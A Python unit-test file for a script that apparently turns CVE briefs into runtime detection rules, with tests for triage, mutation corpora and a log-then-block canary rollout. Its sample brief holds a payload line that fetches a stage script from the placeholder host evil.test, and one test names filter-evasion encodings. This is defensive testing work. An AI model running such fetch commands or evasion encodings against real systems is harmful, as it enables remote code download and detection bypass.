"""Unit tests for scripts/cve_loop.py."""
from __future__ import annotations

import json
from pathlib import Path
import sys
import tempfile
import unittest

sys.path.insert(0, str(Path(__file__).resolve().parent))
import cve_loop  # noqa: E402


SAMPLE_BRIEF = {
    "cve_id": "CVE-2026-42424",
    "title": "Acme RPC Deserialization to Command Execution",
    "hook": "command",
    "affected_package": "com.acme:rpc-core",
    "description": "Untrusted RPC parameter flows into ProcessBuilder.start via com.acme.rpc.Dispatcher",
    "payload_samples": ["wget http://evil.test/stage.sh"],
    "stack_hints": ["com.acme.rpc.Dispatcher."],
}


class CveLoopTest(unittest.TestCase):
    def test_a_report_names_the_case_that_failed(self) -> None:
        output = "\n".join([
            "compiling",
            "FAIL command_grammar/benign-echo (benign, via sink) on the backport",
            "  declared: none",
            "  ended:    driver exited 1",
            *(f"    [Loaded java.lang.C{i} from rt.jar]" for i in range(200)),
            "98/99 rule case(s) matched",
            "1 rule case(s) differ from what their file declares",
        ])
        lines = cve_loop.report_lines(output, 2)
        self.assertEqual(lines[0], "FAIL command_grammar/benign-echo (benign, via sink) on the backport")
        self.assertIn("  ended:    driver exited 1", lines)
        self.assertEqual(lines[-1], "1 rule case(s) differ from what their file declares")
        self.assertNotIn("compiling", lines)
        self.assertLess(len(lines), 70)
        self.assertEqual(cve_loop.report_lines("a\nb\n\nc", 3), ["b", "c"])

    def test_triage_maps_hook_and_existing_rules(self) -> None:
        res = cve_loop.triage_brief(SAMPLE_BRIEF)
        self.assertEqual(res["cve_id"], "CVE-2026-42424")
        self.assertEqual(res["primary_hook"], "command")
        self.assertGreater(res["existing_rule_count_for_hook"], 0)
        self.assertIn("hot_declarative_rule", res["recommended_tracks"])
        self.assertIn("shared_java_rule", res["recommended_tracks"])

    def test_triage_detects_existing_vulhub_coverage(self) -> None:
        res = cve_loop.triage_brief({"cve_id": "CVE-2021-42392", "title": "H2 console JNDI", "hook": "jndi"})
        self.assertTrue(res["already_covered_in_vulhub"])
        self.assertTrue(any("42392" in p for p in res["existing_vulhub_acceptance"]))

    def test_mutate_produces_red_and_blue_corpora(self) -> None:
        res = cve_loop.mutate_brief(SAMPLE_BRIEF)
        techniques = {m["technique"] for m in res["red_team_mutations"]}
        self.assertTrue(
            {"raw", "url_encoded", "double_url_encoded", "json_unicode_escape", "base64_wrapped", "shell_ifs_whitespace"}
            <= techniques
        )
        self.assertGreaterEqual(len(res["blue_team_benign_lookalikes"]), 4)
        self.assertTrue(all(b["expect"] == "allow" for b in res["blue_team_benign_lookalikes"]))

    def test_canary_plan_starts_in_log_mode_with_staged_rollout(self) -> None:
        plan = cve_loop.build_canary_plan(SAMPLE_BRIEF)
        rule = plan["control_json_patch"]["custom_rules"][0]
        self.assertEqual(rule["action"], "log")
        self.assertFalse(rule["outside_request"])
        self.assertEqual(rule["hook"], "command")
        self.assertEqual(plan["stages"][0]["action"], "log")
        self.assertEqual(plan["stages"][0]["canary_percent"], 5)
        self.assertEqual(plan["stages"][-1]["action"], "block")
        self.assertEqual(plan["rollback_triggers"]["fp_count_gt"], 0)

    def test_cli_triage_and_canary_plan_round_trip(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            brief_path = Path(tmp) / "brief.json"
            out_path = Path(tmp) / "plan.json"
            brief_path.write_text(json.dumps(SAMPLE_BRIEF), encoding="utf-8")
            rc = cve_loop.main(["canary-plan", "--brief", str(brief_path), "--out", str(out_path)])
            self.assertEqual(rc, 0)
            saved = json.loads(out_path.read_text(encoding="utf-8"))
            self.assertEqual(saved["cve_id"], "CVE-2026-42424")


if __name__ == "__main__":
    unittest.main()
